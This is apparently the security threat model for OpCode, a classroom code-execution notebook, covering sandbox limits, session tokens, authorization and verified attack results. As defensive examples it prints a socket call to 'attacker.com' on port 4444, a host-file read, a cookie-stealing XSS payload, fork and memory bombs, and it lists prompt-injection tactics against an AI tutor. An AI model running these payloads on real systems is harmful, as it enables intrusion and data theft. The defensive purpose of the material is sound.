# Security Model — OpCode

OpCode runs untrusted code submitted by students, in a classroom setting, on request. The people using it are the people most motivated to break it: a student who wants to see what happens if they run `fork()` in a loop, a student who wants to read what the person next to them wrote, and a student who wants the answer the AI tutor is designed not to give.

This document is the threat model that shaped the build, and the current status of each mitigation.

**Status key:** ✅ implemented and verified · 🔧 configured, not yet load-tested · 📋 planned

**Phase coverage.** Phase 2 built the execution sandbox. Phase 3a built sessions, identity and ownership, with no real-time sync — deliberately deferred so that the ownership model could be settled and attacked before a second transport was pointed at it. **Phase 3b-i added that second transport: Socket.IO real-time sync.** The execution queue and its concurrency cap are 3b-ii and are still outstanding.

Where a Phase 3a control was written to be reused unchanged by 3b's socket handlers, this document says so — and 3b-i is where that claim was tested rather than asserted. The socket layer added **no new authorization decision**: the handshake calls `authenticate`, writes call `applyAction`, privileged operations reach `isOwner`, and the roster gate is owner-room membership, which is `isOwner` evaluated once at handshake against a write-once field. What 3b-i did add is a new *disclosure* (students can read the teacher's live notebook, which is the feature) and a new *amplification* surface (T9), which is the significant new finding of the phase.

---

## Execution sandbox

Code execution is delegated to a **self-hosted [Piston](https://github.com/engineer-man/piston)** instance. Untrusted code never runs in the application's Node process.

Piston sandboxes each job with **Isolate** — the sandbox used in competitive-programming judges — which combines Linux namespaces, `chroot`, per-job unprivileged users, and cgroups. Each submission gets its own box, initialised per run and torn down after; jobs cannot observe or affect each other or the host.

### Two-layer limit enforcement

Limits are applied at two layers, deliberately.

**Layer 1 — per-request, from application code (primary).** Piston's `/api/v2/execute` accepts `run_timeout`, `run_memory_limit`, `compile_timeout`, and `compile_memory_limit` in the request body. These live in `server/src/execution/languages.ts` as `DEFAULT_LIMITS`, with a `LIMIT_OVERRIDES` map for per-language exceptions. This is the primary mechanism because it is version-controlled: the limits are reviewable in the repository, and cannot be lost by a container being recreated.

| Per-request limit | Value | Threat addressed |
|---|---|---|
| `run_timeout` | 5000 ms | infinite loops (wall clock) |
| `run_memory_limit` | 134217728 B (128 MB) | memory bombs |
| `compile_timeout` | 10000 ms | compiler hangs |
| `compile_memory_limit` | 268435456 B (256 MB) | compile-time memory exhaustion |

**Layer 2 — container environment (ceiling).** Container env vars act as a *ceiling* on what a request may ask for, not as a default that gets clamped: Piston rejects a request exceeding the container value rather than silently reducing it. Each container value is therefore set at or above the corresponding per-request value. Three limits are container-only and cannot be set per-request.

| Container setting | Value | Notes |
|---|---|---|
| `PISTON_RUN_TIMEOUT` | 5000 ms | matches per-request |
| `PISTON_RUN_CPU_TIME` | 5000 ms | CPU-time, distinct from wall-clock |
| `PISTON_COMPILE_TIMEOUT` | 20000 ms | headroom above the 10 s per-request value, so a future per-language JVM override is a code change rather than a container rebuild |
| `PISTON_RUN_MEMORY_LIMIT` | 134217728 B | matches per-request |
| `PISTON_COMPILE_MEMORY_LIMIT` | 268435456 B | matches per-request |
| `PISTON_MAX_PROCESS_COUNT` | 32 | container-only — fork bombs |
| `PISTON_MAX_OPEN_FILES` | 64 | container-only — inode exhaustion |
| `PISTON_OUTPUT_MAX_SIZE` | 1048576 B (1 MB) | container-only — hard cap on output flooding |
| `PISTON_MAX_FILE_SIZE` | 1048576 B (1 MB) | container-only — per-file disk cap. **Recommended, not yet applied:** currently running on Piston's 10 MB default. See below. |

The output cap is deliberately set well above the application's own truncation threshold (`MAX_STREAM_BYTES`, 64 KB). The application clamps the stream gracefully and reports the cut **out of band**, on a `truncated` flag the sandbox cannot write; Piston's 1 MB cap is the hard backstop for output the application never receives. Setting the two equal would make the graceful path unreachable and would mean an over-printing student loses their output entirely rather than seeing it clamped.

`PISTON_MAX_FILE_SIZE` is the one row in that table that is a recommendation rather than a record. Piston's default is 10 MB per file, which combined with the 64-file cap lets a single job write roughly 600 MB into its box — a disk-flooding path that T2 names and that none of the other limits closes, since a file is neither output nor memory nor a process. 1 MB matches `PISTON_OUTPUT_MAX_SIZE`, so the two ways a job can produce bulk data have the same ceiling, and it bounds a job's total disk footprint at about 64 MB. It is far above anything a classroom exercise writes — a program saving a CSV of its results works in kilobytes — and a student who needs more than a megabyte in one file is doing something this notebook is not for.

**Origin of this design.** These limits were originally set as container env vars only. During Phase 2 verification, five of the seven were found to be absent from the running container — silently lost during a container recreation — meaning memory, process count, open files, and output size had been running on Piston's defaults (`run_memory_limit` defaults to `-1`, unlimited). A 500 MB allocation succeeded against a documented 128 MB ceiling. Moving the limits into application code was the response: configuration that exists only in shell history is configuration that can vanish without any signal.

---

## Sessions, identity and ownership

Phase 3a introduced the first thing in this application that one user can take from another: a private notebook. Everything below exists because a classroom has two roles with genuinely different rights, and because the people it separates are sitting in the same room and can read each other's screens.

### The principal is a participant

A **participant** is the unit of identity — not a connection, not a browser tab, not an address. Participants are created in exactly two places: `createSession` mints a `teacher`, `joinSession` mints a `student`. In both, `role` is passed as a literal by the server and is never sourced from a request.

A **session** records `ownerId` once, at creation, from the participant the server itself minted for the creator. There is no route, action, or payload that writes it afterwards. "Who owns this session" is decided at the only moment when there is no prior authority to check against, and every privileged operation is a comparison against that one field.

A session holds at most **sixty participants** (`MAX_PARTICIPANTS`). That is a classroom bound first, but it is also the cap on how many tokens one session can be made to mint, which is what stops the per-participant rate limit from being multiplied by joining repeatedly — see the tiers below, and the two limitations that lean on this number. A session at its cap is one of the three join failures collapsed into the uniform 404.

### The token

32 bytes from the CSPRNG, base64url, handed to the client exactly once in the response that created the participant. It encodes **nothing** — not the role, not the session id, not the participant id, not a counter or a timestamp. Two tokens issued a millisecond apart to a teacher and a student are indistinguishable.

That opacity is what makes it safe to hand to page JavaScript. The token lives in `sessionStorage`, where any script on the page can read it, so it must be worth exactly one thing — "look me up" — and must teach a thief nothing beyond the access it already grants. The alternative, a self-describing `sessionId.participantId.hmac`, invites three classic bugs: a non-constant-time comparison, a delimiter turning up inside one of the fields, and claims parsed before the signature is verified. None of them can be written here, because there is nothing in the token to parse.

Only the SHA-256 of the token is stored. Verification hashes the presented token and uses the hash as a map key, so there is no secret-versus-secret comparison anywhere in the path and therefore no timing-safe compare to forget — a wrong token is simply a key that is not present. SHA-256 rather than a KDF is deliberate: KDFs exist to slow dictionary attacks on low-entropy human passwords, and 256 CSPRNG bits have no dictionary.

The token travels in an `Authorization` header and nowhere else — never a query string, which would be written to access logs, kept in browser history, and forwarded in `Referer` to any third-party resource the page loads.

### The join code

The one credential a student types by hand: 8 characters from a 30-character alphabet with every visually ambiguous glyph removed, giving 656,100,000,000 codes. Generated with `crypto.randomInt` — rejection sampling, uniform — rather than `randomBytes()[i] % 30`, which would over-represent the first 16 characters of the alphabet by about 12% at every position.

The figure that matters is not the keyspace but the keyspace divided by the number of live sessions, because a blind guesser wins by hitting any of them. At a deliberately generous 100 concurrent sessions that is 6.561 billion expected guesses, against a limiter permitting 14,400 per day per address.

Keyspace and attack rate are one argument split across two files (`session/codes.ts` and `middleware/rateLimit.ts`), either of which can be edited for a good local reason while the other still looks correct. `test/join-code-strength.test.ts` recomputes the published table from the live constants and asserts it twice: once against the published figures, whose failure message is "the comment is now wrong", and once against policy floors, whose failure message is "the system is now weaker".

### One chokepoint for writes

Every mutation of every document goes through `applyAction(sessionId, participantId, action)` in `session/service.ts`. It takes an identity and an action and has no request, response or socket in its signature — **Phase 3b-i's socket handlers call this exact function**, so the authorization written and attacked in 3a is the authorization that runs over sockets, rather than a second implementation that had to be kept in agreement with it. That was the claim; S5–S8 are where it was tested.

Two rules are the whole authorization model:

1. **Which document is derived from the identity, never from the action.** `ownDocument(session, participant)` takes no identifier, and the action schema has no field for one. The classic "change the id in the request and write to someone else's document" is not defended against here — it is unrepresentable.
2. **Session-level actions require ownership.** `session/setLanguage` changes a property everyone in the room shares, so it is checked against `session.ownerId`.

### Identifiers are addresses, not capabilities

Student forks are copies of the teacher's notebook with cell ids **preserved**, so every participant's document contains the same cell ids as everyone else's. That is deliberate — it is what lets 3b say "the teacher changed cell X" without a per-fork translation table — and its consequence is stated plainly rather than hidden: a cell id is public knowledge and must never be treated as a credential. It is not, because it selects *within* a document that has already been chosen by the token.

Participant ids are public within a session for a similar reason: the teacher's roster returns them and the teacher's read route takes one in its path. Exactly one route in the application accepts a participant id, and it is owner-gated in the handler and again inside `studentDocument`.

### Writes are serialised per session

`SessionStore` hands out copies, so mutating a session is read-modify-write over the whole object — including the teacher's canonical notebook, of which a student's request is holding a copy. Every mutation of a given session therefore queues behind the previous one and re-reads the session **inside** the lock, rather than acting on the copy the auth middleware handed to the route. See T3 for why this is an access-control mechanism and not a concurrency detail.

**Phase 3b-i required no change here, and that is the payoff for where the lock was put.** `serialise` keys on the session id inside `service.ts`, below the transport, so a socket write and an HTTP write to the same session queue in the same chain — the chain is blind to the caller. Had the lock been Express middleware, sockets would have been a second unserialised path straight into the lost-update race described under T3.

What 3b-i did add is **broadcast** ordering, and it is handled the same way rather than left to chance: the event bus is published from *inside* the critical section, so publication order equals commit order by construction rather than by whatever order the runtime happens to resume continuations in. `rev` is assigned inside the lock too, from the document re-read there, so two concurrent writes cannot mint the same number. Delivery order then holds per connection, because Socket.IO preserves it — and does *not* hold across a reconnection, which is exactly what the revision gap check exists for.

One thing deliberately not done: a socket's ping/pong does not count as activity. `touchSession` is called on inbound *messages* only, throttled by the same 60-second window HTTP uses. Otherwise a laptop forgotten on a desk would hold a classroom open to the 12-hour absolute cap and the idle timeout would stop meaning anything.

### Failures are uniform wherever the difference is a fact worth stealing

Two paths deliberately collapse distinct outcomes into one indistinguishable response:

- **Join** — `unknown-code`, `expired` and `full` all become one 404 `JOIN_FAILED`, "That join code is not valid." The real reason goes to the server log, in a field no route reads.
- **Authentication** — no header, an unknown token, a valid token for a *different* session, an expired session, and a participant no longer present all become one 404 `SESSION_NOT_FOUND`, "This session does not exist, or you are not part of it." There is deliberately no 401/404 split, because that pair is an oracle: a 401 would confirm that the session id in the URL is real, making any legitimate token a session-enumeration tool.

A malformed join code is still a 400, and that is not an inconsistency. The alphabet and length are published, so shape is checkable offline; a shape complaint is a fact about the format, not about which sessions exist.

### Rate limiting is tiered, and only some of it is a security control

| Verb | Key | Limit | What it is for |
|---|---|---|---|
| create session | IP | 10/min | the only key available before an identity exists |
| join | IP, **failures only** | 10/min | enumeration — successes are not counted, so a classroom arriving at 9am never touches it |
| action | participant | 240/min | fairness |
| action | session | 3,000/min | blast radius |
| execute | participant | 20/min | fairness |
| execute | session | 300/min | blast radius |
| execute | IP | 600/min | coarse flood backstop, sized so a school NAT never reaches it |

Phase 2's limit was 20 executions/minute/IP, which meant thirty students behind one school NAT shared a single budget of twenty: the control stopped being a defence against abuse and became a denial of service against the users it existed to protect — silently, since the students who lost the race just saw runs fail. Keying a limit on a person requires knowing which person, which is why the execute route moved under a session, and why no unauthenticated execute route was left behind. One would simply have been the bypass.

Every per-IP limit is worth exactly as much as `req.ip`, which is worth exactly as much as Express's `trust proxy` setting. `TRUST_PROXY_HOPS` defaults to **0** — trust nothing — and is required configuration, because the failure is bad in both directions: too low collapses every per-IP limit into one shared bucket and the first busy classroom locks out everyone else; too high lets Express walk into the part of `X-Forwarded-For` that the client wrote, at which point an attacker picks a fresh key per request and every limit in the table is decorative.

---

## Threats and mitigations

### T1 — Sandbox escape / host compromise
**Attack.** Student code reads host files, opens a reverse shell, or reaches internal network services.

```python
open('/etc/passwd').read()
import socket; socket.create_connection(('attacker.com', 4444))
```

**Mitigation.** ✅ All execution is delegated to Piston; the application process never evaluates submitted code. Isolate confines each job to its own namespace and chroot with a per-job unprivileged user. The Piston container is reachable only from the application server, not from the browser or the public internet. Verified end-to-end via attacks 4–8 below (host file read, both DNS and raw-IP outbound connections, chroot enumeration, runtime tamper attempt).

### T2 — Resource exhaustion
**Attack.** Kill the service without escaping it — infinite loops, memory bombs, fork bombs, disk flooding.

**Mitigation.** ✅ The limits above, enforced by Isolate at the cgroup level, and verified by execution (attacks 1, 2, 11, 12 below). Application-layer rate limiting sits in front, so the sandbox's per-job limits are not the only defence against a scripted flood. Phase 2 verified this as 20 executions/minute/IP, at 20×200 followed by 429 with a structured error body; Phase 3a replaced that single tier with the per-participant, per-session and per-IP tiers in the table above, for the reason given there.

**Caveat — the sandbox bounds a job, not the host.** During verification, a fork bomb rendered the development machine unresponsive even though Isolate correctly refused the 33rd process. The cause was the layer *above* the sandbox: Docker Desktop on Windows runs containers inside a WSL2 VM which by default may claim up to half the host's RAM and every core, with no ceiling of its own. A rapid fork/refuse/retry loop generated enough churn to saturate the VM, and through it the host.

Nothing escaped the sandbox and no host file was touched — this is an availability impact, not a confinement failure. But it is a real qualification on the claim that submissions cannot affect the host system, and the mitigation belongs at the VM layer, not the sandbox layer. A `.wslconfig` capping WSL2 memory and processor count bounds the blast radius. On a Linux host the equivalent is a memory and CPU limit on the Piston container itself (`--memory`, `--cpus`), which is what a deployment should use.

**Caveat — a per-job limit says nothing about the sum of jobs.** Every figure in the tables above bounds one job. None of them bounds how many jobs run at once, and the aggregate is the number the host actually has to survive.

`PISTON_MAX_CONCURRENT_JOBS` defaults to **64**, so the ceiling this configuration permits is 64 × 128 MB ≈ **8 GB** of run memory, or 64 × 256 MB ≈ 16 GB if those jobs are compiling — against a WSL2 VM holding 4 GB in this environment. Ordinary classroom traffic reaches the same place with no attacker involved: thirty students running at once is 30 × 128 MB ≈ 3.8 GB, already at the VM's limit, and a full sixty-seat session compiling C++ is 60 × 256 MB ≈ 15 GB, nearly four times it.

This is the same shape as the caveat above and as Phase 2's per-IP rate limit: a correctly-enforced limit on the inner unit — one job, one address — says nothing about the sum, and the sum is what falls over. It is worth naming as a pattern rather than as three separate surprises, because the next limit added to this system will have the same property unless someone asks the question deliberately.

The missing control is a queue: bounded concurrency in front of the execution service, so the number of jobs in flight is the application's decision rather than Piston's default. **Both the queue and the concurrency cap it enforces are Phase 3b-ii, still outstanding.** Until then the ceiling is `max_concurrent_jobs`, which a deployment should set from the VM's memory divided by the *compile* ceiling rather than leave at 64 — and the aggregate remains unverified either way: nothing in this document has been tested with more than a handful of simultaneous jobs.

The general lesson recorded here: a limit on the innermost layer does not bound aggregate pressure on the layers hosting it. Defence in depth requires each layer to carry its own ceiling.

### T3 — Privileged event spoofing
**Attack.** A student opens DevTools and issues an operation only the teacher should be able to issue — overwriting the canonical notebook, changing the language everyone is working in, ending the session, or claiming the teacher role on the way in.

```js
socket.emit('cells:update', { cells: [...] })
```

**Mitigation.** ✅ *(Phase 3a)* Ownership is recorded server-side at creation and compared on every privileged operation. Role is minted by the server and never read from a payload: every schema is `.strict()`, so a body carrying `role` is **rejected with a 400 rather than ignored** — which is the difference between a rule somebody has to keep remembering and one the parser enforces. Session-level operations (`session/setLanguage`, `DELETE /sessions/:id`) are checked against `session.ownerId`. Document actions cannot name a document at all, so a student's write reaches their own fork or nothing.

Verified by attacks A4, A5, A6, A7 and A8 below — each attempted, not inspected.

**Two assumptions in the Phase 2 statement of this threat did not survive Phase 3a.**

**1. "Every privileged handler re-checks the acting *socket* against the stored owner" is the wrong unit.** The security principal is a participant, and one participant can hold several connections — two tabs, a reconnect, a phone alongside a laptop. A check keyed on a socket object re-derives identity per transport instead of looking it up, which means the answer to "may this person do this" would depend on which pipe the request arrived down.

**Phase 3b-i resolved this the right way, and it is now verified rather than intended.** A connection is resolved to a participant exactly once, in `realtime/handshake.ts`, and `socket.data` carries `sessionId` and `participantId` *only* — deliberately not `role` and not `isOwner`, because a long-lived connection cacheing an authorization fact is precisely the drift the store contract warns about. `isOwner` is consulted once at handshake and consumed rather than stored: it decides room membership, which is the durable form of the answer and cannot go stale because `ownerId` is written once at creation. Every privileged operation still re-reads the session inside `applyAction`'s lock and asks `isOwner` there.

Verified by S5–S8 below (a student's own live socket, aimed at operations that are not theirs) and by S14, which confirms from a second student's console that a fork edit produces no cross-participant event at all.

**2. Spoofing does not require an access-control failure.** The Phase 2 text frames the threat entirely as "a client sends an event it should not be allowed to send", so the defence is "check the sender". But there is a path to the same outcome — a student's edit replacing the teacher's canonical notebook — in which every check passes and every request is legitimate.

`SessionStore` hands out copies, so a mutation is read-modify-write over the whole session object, and that object contains the teacher's notebook. A student's request reads the session, applies a perfectly authorized edit to their own fork, and writes the whole thing back. If the teacher's write landed in between, the student's stale copy of `session.notebook` goes back over it and the teacher's edit is silently rolled back: a student overwriting the canonical document, which is precisely what this threat is about, reached without any authorization check being wrong and leaving nothing in the log but two 200s.

On the current in-memory store that window happens to be closed — there is no `await` between the read and the write, so a handler runs to completion in one microtask turn. That is an accident of the implementation, not a property of the design. It reopens the moment anyone adds a single `await` to that function (an audit log, a metric), and it does not exist at all once the store is Redis and every call is a real round trip. So the ordering is made explicit rather than inherited from the runtime: every mutation of a given session queues behind the previous one and re-reads the session inside the lock. On Redis the same call sites become a `WATCH`/`MULTI` compare-and-set or a Lua script, with no change in shape.

The general form is worth keeping: an authorization model that holds only because of how the runtime happens to schedule is not an authorization model, it is a race that has not happened yet.

### T4 — Session enumeration
**Attack.** Join codes are short; script the keyspace and walk into other classrooms.

**Mitigation.** ✅ *(Phase 3a)* Codes are drawn from a CSPRNG with uniform sampling, never sequential: 8 characters over a 30-character ambiguity-free alphabet, 656,100,000,000 possibilities. Failed joins are limited to 10 per minute per address, with successes not counted. Sessions expire — 4 hours idle, 12 hours absolute — and expiry is enforced on every read rather than left to the sweeper, so a session is dead the moment it is due rather than the moment the sweeper next runs; a reaped session releases its code. The join code is returned only to the owner, so a student's session view never carries it at all (A12).

**The Phase 2 mitigations were necessary and not sufficient.** A cryptographic RNG, a per-IP rate limit and an expiry policy bound *how many* guesses an attacker gets. None of them bounds *what a guess returns*, and that is the half the Phase 2 text did not state.

If the response distinguishes "no such code" from "that code expired" or "that session is full", every guess pays out more than a yes/no. "Expired" confirms that a code was real, which partitions the keyspace into the small set that has ever existed and the enormous set that has not — and the small set is the thing an attacker is actually trying to find. "Full" confirms a session is live right now and popular enough to be worth attacking. Worse, expiry is *listed as a mitigation* and would be the source of the oracle: the longer the system runs, the more codes have expired, so the control limiting a stolen code's value would be the control handing out confirmations.

So error uniformity is not a fourth nicety alongside the other three — it is what makes the other three worth what they claim. `JoinFailure.detail` carries the real reason to the log and is never serialised into a response; all three cases become one 404. The same reasoning drives the authentication path's refusal to split 401 from 404 (see above), which is what stops any legitimate token from becoming a session-id oracle.

Two further dependencies the Phase 2 text did not name:

- **"Rate-limited per IP" assumes `req.ip` means something.** With `trust proxy` set too high it comes from a header the client wrote, and the sentence stays true while the control is gone. See `TRUST_PROXY_HOPS`.
- **The arithmetic justifying 8 characters lives in a different file from the code length.** Keyspace and permitted guess rate are one argument split across `session/codes.ts` and `middleware/rateLimit.ts`; `join-code-strength.test.ts` is the tripwire that fails when they drift apart, because the alternative is a block comment that goes on claiming "1,248 years" after the number has quietly become something else.

Verified by attack A13 (ten identical 404s, then a 429) and attack A9 (a valid token asking about another session gets the same 404 as an unknown token).

### T4b — Limit outcomes misreported to the student
**Attack.** Not an attack — a correctness property the rest of this document depends on. A limit that fires but is described wrongly is indistinguishable, to the person affected, from a limit that did not fire.

**Mitigation.** ✅ Limit outcomes are classified from Piston's `status` field, not from the kill signal. A timeout and an output-limit kill both produce `SIGKILL`, so signal alone cannot distinguish them; `TO`, `OL`/`EL`, and `RE` + exit 137 map to `timeout`, `outputLimit`, and `memoryLimit` respectively. The compile stage is classified before the run stage, since a compile that blew a limit means no program ran. A segfault (`SG`) is deliberately *not* treated as a limit outcome — it is the student's own program failing, and they should see it as such.

### T5 — XSS via program output
**Attack.** Student code prints markup, which then executes in whoever views the output — including the teacher.

```python
print("<img src=x onerror='fetch(`/steal?c=`+document.cookie)'>")
```

**Mitigation.** ✅ Program output is rendered as a JSX text child, which React escapes automatically. `dangerouslySetInnerHTML` appears nowhere in the output path. Model output is treated as untrusted and rendered the same way. Verified by inspection of the render path in Phase 1 and end-to-end once execution was wired (attack 3 below).

The defence is structural — output is never parsed as markup — rather than sanitisation-based. This is also why the DOMPurify advisories inherited through `monaco-editor` do not touch the output path: nothing in it sanitises, because nothing in it renders markup. See the note under **Known limitations**.

**Phase 3b-i kept that property deliberately.** The Phase 3a text warned that the DOMPurify exposure "changes in Phase 3b, when the teacher's text is pushed into every student's editor" — because the reason it is unreachable today is that Monaco is only ever fed the local user's own document. Pushing one participant's text into another participant's Monaco instance would have made it reachable. So the student's live view of the teacher's notebook (`CanonicalPane`) renders as React text children inside `<pre>`, **not** as a Monaco editor, and the same is true of the rescue buffer's preview. One participant's text never reaches another participant's Monaco instance. `student-sync.test.ts` asserts there are zero `.monaco-editor` nodes inside the pane while the student's own cells still have one, so the property cannot be quietly undone by someone adding syntax highlighting.

### T6 — Prompt injection against the AI tutor
**Attack.** The tutor is designed to withhold complete solutions. Students will attempt to override that: direct instruction override, role-play framing, claimed authority, encoding tricks, language switching, incremental extraction.

**Mitigation.** 📋 *(Phases 4–5)* Layered:
1. Student code is delimited as data and never concatenated into the system prompt.
2. The withholding constraint is restated *after* the untrusted content.
3. Responses containing a complete solution when one isn't warranted are rejected and regenerated.
4. Attempt counts are tracked server-side, so escalation cannot be forced by a client claim.
5. A red-team suite of documented injection attempts is run against the tutor, and the leak rate is measured before and after prompt hardening.

### T7 — Credential and configuration exposure
**Attack.** Read service URLs or keys out of network requests in DevTools.

**Mitigation.** 🔧 The browser never contacts Piston or the model backend directly. Language identifiers, runtime versions, timeouts, and service URLs are resolved server-side; the client sends only a friendly language name. Service addresses come from environment configuration. `compileOutput` is additionally filtered to strip trailing lines naming Piston's internal wrapper commands (`chmod`, `rename`, `mv`, `cp`, `rm`) — these are artifacts of Piston's own setup scripts (e.g. the rename step that appends a file extension) and would otherwise expose internal tooling structure to students. The filter is scoped to the compile stage only, since that stage never runs student code — runtime stderr is left untouched so a student's own program output is never at risk of being silently stripped.

Phase 3a added two things. The execute route's `language` field is now validated for shape and then **ignored** in favour of the session's stored language, closing a small hole: a student could otherwise run Python in a C++ lesson, or probe which runtimes exist by sending each id in turn (A10). And the server declines to describe itself — `x-powered-by` is disabled, CORS names one exact origin rather than `*`. CORS is not what protects a session, being browser-enforced and silent to any non-browser client; the bearer token is.

The status stays 🔧 rather than ✅ because the part of this threat concerning actual credentials is untestable until there are any: the model backend arrives in Phase 4.

### T8 — Cross-student data access
**Attack, as stated in Phase 2.** Request another student's workspace by guessing an identifier.

**The threat is possession, not guessing.** That framing assumed identifiers are secret and that unguessability is the defence. In Phase 3a neither holds, by design:

- the roster hands the teacher every participant id, and the teacher's read route takes one in its path — a participant id is an address, and is meant to be;
- forks preserve cell ids, so every student's document contains the same cell ids as every other student's. A student can name a cell in a document they have never seen.

Unguessability is therefore not available as a defence, and would be the wrong one anyway: it would make the system secure only for as long as nobody in the room talked to anybody else, which is not a property a classroom has.

**Mitigation.** ✅ *(Phase 3a)* An identifier is not a capability.

- `ownDocument` takes no identifier and the "my workspace" route has none in its path. Which document comes back is a function of the authenticated participant and nothing else, so the whole class of "change the id in the request and read someone else's work" has nothing to change.
- The action schema has no field naming a document, and `.strict()` rejects a body that invents one.
- The one route that accepts a participant id is owner-gated in the handler and again inside `studentDocument`, whose signature demands the acting participant precisely so that calling it without one is not something you can do by forgetting.
- A non-owner gets 403 for **any** id, including their own — they have a route that needs no id at all. Allowing "your own id is fine" would add a branch whose only purpose is to make the dangerous path reachable by more callers.

Verified by attacks A1, A2, A3 and A7. Attack A7 is the one that matters: a `cell/edit` naming a cell id shared with the teacher and with another student is *accepted*, applies to the attacker's own fork, and leaves both other copies byte-for-byte untouched.

### T9 — Amplification and self-inflicted flood on the real-time transport
**Attack.** The socket transport answers an *empty* message with a whole document. Send resync requests in a loop and make the server do unbounded work for no cost.

```js
for (let i = 0; i < 10000; i++) socket.emit('session:resync')
```

**Mitigation.** ✅ *(Phase 3b-i)* A per-participant resync budget, enforced in `realtime/limits.ts`, refusing before the store is read. A snapshot is additionally bounded by the document caps (`MAX_CELLS_PER_DOC` × `MAX_CELL_CODE_LENGTH`). Verified by S11.

**This entry exists because the first version of the control was worse than the problem, and that is the part worth recording.**

The socket transport does not pass through `express-rate-limit` at all — that is Express middleware, and a socket emit never reaches it. So without a deliberate answer, Phase 3b-i would have *removed* a Phase 3a control: a student who sent edits over a socket would have had no action budget while this document went on describing 240 a minute. A new transport that is a bypass of an existing control is worse than no new transport. `realtime/limits.ts` therefore enforces the same numbers, imported from `middleware/rateLimit.ts` rather than retyped, with `socket-limits.test.ts` driving both transports to their refusal point and asserting the two numbers are the same number.

**The resync budget then failed in the opposite direction, and it took a churn test to see it.**

The first ceiling was twelve a minute, on the reasoning that "a client resyncing twelve times a minute is reconnecting in a loop, and throttling it is the correct response to that too". That reasoning inverts what the control is for. **A resync is how a client recovers.** Throttling one does not slow an abusive client down; it strands an honest one with a stale document and no way back. Every reconnection cost *two* resyncs (own document and canonical notebook were separate messages), so twenty reconnections — an ordinary flapping wifi, not an attack — blew straight through the ceiling.

And then the client answered each refusal by resyncing again. The refusal was refused for the same reason, and the loop ran at whatever rate the network allowed. **Measured with the guard removed: 5,058 rejections in the first 900 ms, 23,797 within three seconds — roughly eight thousand messages per second from a single browser tab.** Silent: nothing thrown, nothing logged, and the only symptom visible to the user was a notebook that had quietly stopped updating.

This is the significant finding of the phase, and the shape of it is worth generalising:

- **It is remotely triggerable and needs no authorization failure.** Every message is legitimate, sent by a real participant with a valid token, doing nothing they are not entitled to do.
- **It is reachable by accident.** The trigger is bad wifi, not malice. A classroom on a flaky network is the expected environment, so the worst case is thirty tabs doing this at once.
- **The control caused it.** The flood does not exist without the rate limit; the limit is what the client was reacting to. A limit whose refusal provokes more traffic is not a limit.

Three changes, all verified:

1. **A refusal for being too busy is never answered with more traffic.** `RATE_LIMITED` returns from the client's rejection handler without retrying. The client is stale, and the next reconnection or the next detected revision gap will resync it — both events, not retries. Recovery is a single bounded timer, never a loop.
2. **A reconnection costs one resync, not two.** `notebook:resync` and `canonical:resync` merged into one `session:resync` returning both documents, which also guarantees the two are read at the same instant. Requests are coalesced client-side, so two consumers noticing the same missed message cost one request.
3. **The ceiling moved to sixty a minute** — far above any honest client, still bounding the amplification, which is what the number is actually for.

**A throttled client is never silently stale.** Being behind and unable to ask is a state a client can sit in for a while, so it is surfaced: `session:resync` refusals carry `actionId: null` (actions always carry one), which drives a "catching up… this notebook may be out of date" indicator. A notebook that has stopped updating looks exactly like one that is current, and that is the failure the indicator exists to prevent.

Regression-tested at the point that matters: `student-sync.test.ts` exhausts the budget from a real browser and asserts the rejection count stops climbing once the client stops asking. Removing the guard makes it fail with tens of thousands of messages, which is how the numbers above were measured.

---

## Verification

Mitigations are confirmed by executing the attacks, not by reading the code. The Phase 2 attacks are run through the application UI so the full path is exercised, not just the sandbox in isolation; the Phase 3a attacks are issued against the running server the way an attacker's own client would issue them; the Phase 3b-i attacks are driven from a student's own browser console against their own live socket, which is the position a real attacker occupies.

### Phase 2 — execution sandbox

| # | Attack | Result |
|---|---|---|
| 1 | `while True: pass` | ✅ Killed at 5,079 ms, classified `timeout`. Service unaffected. |
| 2 | Fork bomb (`while True: os.fork()`) | ✅ `BlockingIOError: [Errno 11]` — `fork()` refused at the 32-process cap. Re-run after the limits fix; the earlier pass was against Piston's default of 64. Sandbox unaffected; see the host-availability caveat under T2. |
| 3 | `print("<script>alert(1)</script>")` | ✅ Rendered as literal text; no script execution. |
| 4 | Outbound connection by hostname | ✅ `socket.gaierror: [Errno -3]` — name resolution unavailable. |
| 5 | Outbound connection by raw IP | ✅ `OSError: [Errno 101] Network is unreachable` — no route exists in the job's network namespace. Not a resolver-only block. |
| 6 | Read `/etc/shadow` | ✅ `PermissionError: [Errno 13]` — jobs run unprivileged. |
| 7 | Enumerate box root | ✅ `['etc','piston','usr','tmp','proc','lib64','lib','dev','bin','box']` — minimal chroot. No `/home`, `/root`, or `/var`. The readable `/etc/passwd` is the jail's own stock file, not the host's. |
| 8 | Write to the language runtime (`/piston/packages/.../socket.py`) | ✅ `PermissionError: [Errno 13]` — runtimes are read-only. A student cannot tamper with the standard library that later submissions import. |
| 9 | Persist a file across runs (`/tmp/escape.txt`) | ✅ Absent on the following run. Each job gets a fresh box; no state carries between students. |
| 10 | Trigger Piston's internal wrapper output (chmod/rename lines) leaking into a student-visible field | ✅ Filtered from `compileOutput`. A program that deliberately prints the identical chmod line to its own stderr at runtime still displays it correctly — confirms the filter targets tool noise, not arbitrary matching text. |
| 11 | Memory bomb (`bytearray(500 MB)`) | ✅ Killed at the 128 MB limit, exit 137, peak reported at 128.0 MB. Classified as `memoryLimit` and shown as a named limit message, not a raw kill. Previously exited 0 having allocated 492.7 MB — this is the test that exposed the missing-limits defect. |
| 12 | Output flood (`print('A' * 2_000_000)`) | ✅ Classified as `outputLimit` at the 1 MB hard cap, with the partial output still shown to the student rather than discarded. |
| 13 | Graceful truncation (`print('A' * 200_000)`) | ✅ Exit 0, no limit tripped, 64 KB delivered with `truncated: true` on the response and rendered as a Notice. Nothing is appended to the stream — stdout comes back matching `/^A+$/` — and a program printing the former `… output truncated` marker is flagged `truncated: false`, so the signal cannot be forged by the party it describes. Exercises the application's own clamp path, which was unreachable while the container cap sat below it. |
| 14 | Sandbox internals leaking into student-visible stderr | ✅ Bash job-control lines, isolate's `Sandbox keeper received fatal signal 6`, and `/piston/packages/...` path prefixes are stripped. A genuine segfault still shows `Segmentation fault`, and a student's own stderr is preserved verbatim. |
| 15 | Open-file exhaustion (open 200 files in `/tmp`) | ✅ `[Errno 24] Too many open files` after 61 student files — 61 plus the three standard descriptors is the 64-file cap. Surfaces as a catchable `OSError`, so the student can handle it rather than being killed. |
